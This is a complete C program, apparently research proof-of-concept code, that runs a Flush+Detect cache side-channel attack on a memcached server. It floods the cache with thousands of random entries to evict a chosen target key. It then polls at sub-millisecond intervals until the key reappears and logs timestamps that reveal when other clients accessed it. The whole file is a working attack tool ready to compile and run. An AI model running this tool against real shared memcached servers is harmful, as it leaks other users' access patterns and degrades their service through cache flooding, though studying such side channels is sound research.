/*
 * huge_flush_attacker.c
 * 
 * Flush+Detect attack on memcached using large-scale cache eviction.
 * Repeatedly flushes a configurable number of key-value pairs to evict a target key,
 * then busy checks until the key reappears (client access), logs the detection,
 * and repeats the cycle.
 * 
 * WORKFLOW:
 *   1. Flush FLUSH_COUNT random key-value pairs to evict the target key from cache
 *   2. Busy check if the target key reappears
 *   3. Log timestamp when key is detected
 *   4. Repeat steps 1-3
 * 
 * USAGE:
 *   ./huge_flush_attacker <target_key> <key_size> <value_size> [host] [port] [--quiet]
 * 
 * PARAMETERS:
 *   target_key   - The key to monitor for client access
 *   key_size     - Size of keys in bytes (1-250)
 *   value_size   - Size of values in bytes (1-1048576)
 *   host         - Memcached server hostname (default: localhost)
 *   port         - Memcached server port (default: 11211)
 *   --quiet      - Suppress console output (optional flag)
 * 
 * CONFIGURATION:
 *   FLUSH_COUNT  - Number of random KV pairs to insert for flushing (macro)
 * 
 * EXAMPLES:
 *   ./huge_flush_attacker mykey 20 100
 *   ./huge_flush_attacker test_key 30 512 localhost 11211
 *   ./huge_flush_attacker mykey 20 100 localhost 11211 --quiet
 * 
 * OUTPUT:
 *   - Logs detected client access timestamps to ./attacker_guess.timestamp
 *   - Reports flush/detect cycles in console (unless --quiet)
 * 
 * COMPILATION:
 *   gcc -Wall -o huge_flush_attacker huge_flush_attacker.c -lmemcached -lrt
 */

#define _POSIX_C_SOURCE 199309L
#define _DEFAULT_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <signal.h>
#include <libmemcached/memcached.h>

// ==================== CONFIGURATION ====================
#define FLUSH_COUNT 5000            // Number of random KV pairs to flush with
// =======================================================

#define MAX_KEY_SIZE 250
#define MAX_VALUE_SIZE 1024 * 1024  // 1MB
#define BUSY_CHECK_INTERVAL_US 100  // Busy check every 100 microseconds
#define TIMESTAMP_FILE "attacker_guess.timestamp"
#define MAX_BUSY_CHECKS_PER_LOG 10000  // Log progress every N checks

volatile sig_atomic_t keep_running = 1;
int quiet_mode = 0;

void signal_handler(int signum) {
    keep_running = 0;
    if (!quiet_mode) {
        printf("\n[INTERRUPTED] Stopping attack...\n");
    }
}

// Get current timestamp in nanoseconds
long long get_timestamp_ns() {
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    return (long long)ts.tv_sec * 1000000000LL + ts.tv_nsec;
}

// Get current time in seconds (double precision)
double get_time_sec() {
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    return ts.tv_sec + ts.tv_nsec / 1e9;
}

// Generate random alphanumeric string
static void generate_random_string(char *str, size_t length) {
    static const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    for (size_t i = 0; i < length - 1; i++) {
        str[i] = charset[rand() % (sizeof(charset) - 1)];
    }
    str[length - 1] = '\0';
}

// Insert multiple random key-value pairs to flush the cache
// Returns: number of successful insertions
static int flush_with_random_pairs(memcached_st *memc, size_t key_size, size_t value_size, int count) {
    char *key = malloc(key_size + 1);
    char *value = malloc(value_size);
    
    if (!key || !value) {
        fprintf(stderr, "Memory allocation failed\n");
        free(key);
        free(value);
        return -1;
    }
    
    int successful = 0;
    
    for (int i = 0; i < count && keep_running; i++) {
        generate_random_string(key, key_size + 1);
        generate_random_string(value, value_size);
        
        memcached_return_t rc = memcached_set(memc, key, key_size, value, value_size,
                                             (time_t)0, (uint32_t)0);
        
        if (rc == MEMCACHED_SUCCESS) {
            successful++;
        }
    }
    
    free(key);
    free(value);
    
    return successful;
}

// Check if target key exists in cache
// Returns: 1 if present, 0 if not found, -1 on error
static int is_key_present(memcached_st *memc, const char *key, size_t key_len) {
    memcached_return_t rc;
    size_t value_length;
    uint32_t flags;
    
    char *retrieved_value = memcached_get(memc, key, key_len,
                                         &value_length, &flags, &rc);
    
    if (rc == MEMCACHED_SUCCESS) {
        free(retrieved_value);
        return 1;
    } else if (rc == MEMCACHED_NOTFOUND) {
        return 0;
    } else {
        if (!quiet_mode) {
            fprintf(stderr, "GET error: %s (rc=%d)\n", memcached_strerror(memc, rc), rc);
        }
        return -1;
    }
}

// Busy check until key reappears (client access detected)
// Returns: 1 if detected, 0 if interrupted
static int busy_check_for_key(memcached_st *memc, const char *key, size_t key_len, 
                               double start_time) {
    int check_count = 0;
    double busy_check_start = get_time_sec();
    
    if (!quiet_mode) {
        printf("[%.2fs]   Busy checking started (key_len=%zu)...\n", 
               busy_check_start - start_time, key_len);
    }
    
    // Verify key is actually missing before we start checking
    int initial_check = is_key_present(memc, key, key_len);
    if (initial_check == 1) {
        if (!quiet_mode) {
            printf("[%.2fs]   ⚠ WARNING: Key is ALREADY present at busy check start!\n", 
                   get_time_sec() - start_time);
        }
        return 1;  // Key already there
    }
    
    while (keep_running) {
        usleep(BUSY_CHECK_INTERVAL_US);
        
        int present = is_key_present(memc, key, key_len);
        check_count++;
        
        if (present == 1) {
            // Key reappeared - client accessed it!
            double current_time = get_time_sec();
            if (!quiet_mode) {
                printf("[%.2fs] ✓✓✓ Key FOUND after %d checks (%.2fs of busy checking)\n", 
                       current_time - start_time, check_count, current_time - busy_check_start);
            }
            return 1;
        } else if (present == -1) {
            if (!quiet_mode) {
                fprintf(stderr, "[%.2fs] Error during busy check at check #%d\n", 
                       get_time_sec() - start_time, check_count);
            }
        }
        
        // Print progress periodically with a sample check
        if (!quiet_mode && check_count % MAX_BUSY_CHECKS_PER_LOG == 0) {
            double current_time = get_time_sec();
            printf("[%.2fs]   Still checking... (%d checks, %.2fs elapsed, present=%d)\n", 
                   current_time - start_time, check_count, current_time - busy_check_start, present);
        }
    }
    
    if (!quiet_mode) {
        printf("[%.2fs]   Busy check interrupted after %d checks\n", 
               get_time_sec() - start_time, check_count);
    }
    return 0;  // Interrupted
}

int main(int argc, char *argv[]) {
    // Check for --quiet flag first
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--quiet") == 0) {
            quiet_mode = 1;
            break;
        }
    }
    
    if (argc < 4) {
        fprintf(stderr, "Usage: %s <target_key> <key_size> <value_size> [host] [port] [--quiet]\n", argv[0]);
        fprintf(stderr, "\nExamples:\n");
        fprintf(stderr, "  %s mykey 20 100\n", argv[0]);
        fprintf(stderr, "  %s test_key 30 512 localhost 11211\n", argv[0]);
        return 1;
    }
    
    char *target_key = argv[1];
    size_t key_size = atoi(argv[2]);
    size_t value_size = atoi(argv[3]);
    char *host = (argc >= 5 && strcmp(argv[4], "--quiet") != 0) ? argv[4] : "localhost";
    int port = (argc >= 6 && strcmp(argv[5], "--quiet") != 0) ? atoi(argv[5]) : 11211;
    
    size_t target_key_len = strlen(target_key);
    
    // Validate parameters
    if (key_size == 0 || key_size > MAX_KEY_SIZE) {
        fprintf(stderr, "Invalid key size. Must be between 1 and %d\n", MAX_KEY_SIZE);
        return 1;
    }
    
    if (value_size == 0 || value_size > MAX_VALUE_SIZE) {
        fprintf(stderr, "Invalid value size. Must be between 1 and %d\n", MAX_VALUE_SIZE);
        return 1;
    }
    
    // Setup signal handler and random seed
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);
    srand(time(NULL));
    
    if (!quiet_mode) {
        printf("=== Memcached Huge Flush Attack ===\n");
        printf("Server: %s:%d\n", host, port);
        printf("Target key: %.*s%s (length: %zu)\n", 
               (int)(target_key_len > 60 ? 60 : target_key_len), target_key,
               target_key_len > 60 ? "..." : "", target_key_len);
        printf("Flush count: %d random KV pairs (MACRO)\n", FLUSH_COUNT);
        printf("Flush key size: %zu bytes\n", key_size);
        printf("Flush value size: %zu bytes\n", value_size);
        printf("Timestamp file: %s\n\n", TIMESTAMP_FILE);
        
        // Print first few bytes of target key in hex for debugging
        printf("Target key (hex): ");
        for (size_t i = 0; i < (target_key_len > 32 ? 32 : target_key_len); i++) {
            printf("%02x", (unsigned char)target_key[i]);
        }
        if (target_key_len > 32) printf("...");
        printf("\n\n");
    }
    
    // Initialize memcached connection
    memcached_st *memc = memcached_create(NULL);
    if (!memc) {
        fprintf(stderr, "Failed to create memcached object\n");
        return 1;
    }
    
    memcached_return_t rc;
    memcached_server_st *servers = memcached_server_list_append(NULL, host, port, &rc);
    rc = memcached_server_push(memc, servers);
    memcached_server_list_free(servers);
    
    if (rc != MEMCACHED_SUCCESS) {
        fprintf(stderr, "Failed to connect: %s\n", memcached_strerror(memc, rc));
        memcached_free(memc);
        return 1;
    }
    
    if (!quiet_mode) {
        printf("Connected successfully!\n\n");
    }
    
    // Open timestamp log file
    FILE *timestamp_file = fopen(TIMESTAMP_FILE, "w");
    if (!timestamp_file) {
        fprintf(stderr, "Failed to open timestamp file: %s\n", TIMESTAMP_FILE);
        memcached_free(memc);
        return 1;
    }
    
    fprintf(timestamp_file, "# Timestamp(ns), Detection#, Event\n");
    fflush(timestamp_file);
    
    int detection_count = 0;
    int cycle_count = 0;
    double start_time = get_time_sec();
    
    if (!quiet_mode) {
        printf("Starting huge flush attack loop...\n\n");
    }
    
    // Main attack loop
    while (keep_running) {
        cycle_count++;
        double cycle_start = get_time_sec();
        
        if (!quiet_mode) {
            printf("=== Cycle #%d ===\n", cycle_count);
        }
        
        // Step 1: Flush with random key-value pairs to evict target
        int successful = flush_with_random_pairs(memc, key_size, value_size, FLUSH_COUNT);
        
        if (successful < 0) {
            fprintf(stderr, "Flush operation failed\n");
            break;
        }
        
        double after_flush = get_time_sec();
        
        if (!quiet_mode) {
            printf("[%.2fs] Flushed %d/%d pairs (%.2fs)\n", 
                   after_flush - start_time, successful, FLUSH_COUNT, 
                   after_flush - cycle_start);
        }
        
        // Step 2: Check ONCE if target key is present after flush
        int present = is_key_present(memc, target_key, target_key_len);
        
        if (present == 1) {
            // Key is STILL present after flush - need to flush more, restart cycle
            if (!quiet_mode) {
                printf("[%.2fs] ⚠ Target key STILL PRESENT after flush (not evicted yet)\n", 
                       after_flush - start_time);
                printf("[%.2fs] Restarting flush cycle...\n\n", after_flush - start_time);
            }
            
            // DON'T log as detection - just continue to next cycle to flush again
            continue;
        } else if (present == 0) {
            // Key is NOT present - successfully evicted, now start busy checking
            if (!quiet_mode) {
                printf("[%.2fs] ✓ Target key CONFIRMED EVICTED, starting busy check...\n", 
                       after_flush - start_time);
            }
        } else {
            // Error checking
            if (!quiet_mode) {
                printf("[%.2fs] ⚠ Error checking key presence\n", after_flush - start_time);
            }
            // Try to continue anyway
        }
        
        // Step 3: Busy check until key reappears (only runs if key was absent in step 2)
        if (present == 0 && busy_check_for_key(memc, target_key, target_key_len, start_time)) {
            // Key detected - log it
            detection_count++;
            long long timestamp = get_timestamp_ns();
            double current_time = get_time_sec();
            
            if (!quiet_mode) {
                printf("[%.2fs] *** CLIENT ACCESS DETECTED (BUSY CHECK) ***\n", current_time - start_time);
                printf("         Detection #%d (Cycle #%d) at %lld ns\n", 
                       detection_count, cycle_count, timestamp);
                printf("         Cycle duration: %.2fs\n\n", current_time - cycle_start);
            }
            
            fprintf(timestamp_file, "%lld, %d, CLIENT_ACCESS\n", 
                   timestamp, detection_count);
            fflush(timestamp_file);
        } else {
            // Interrupted
            break;
        }
    }
    
    // Final statistics
    double total_time = get_time_sec() - start_time;
    
    if (!quiet_mode) {
        printf("\n=== Attack Summary ===\n");
        printf("Total cycles: %d\n", cycle_count);
        printf("Total detections: %d\n", detection_count);
        printf("Total runtime: %.2f seconds\n", total_time);
        if (detection_count > 0) {
            printf("Average time per detection: %.2f seconds\n", total_time / detection_count);
        }
        printf("\nTimestamps logged to: %s\n", TIMESTAMP_FILE);
    }
    
    // Cleanup
    fclose(timestamp_file);
    memcached_free(memc);
    
    return 0;
}
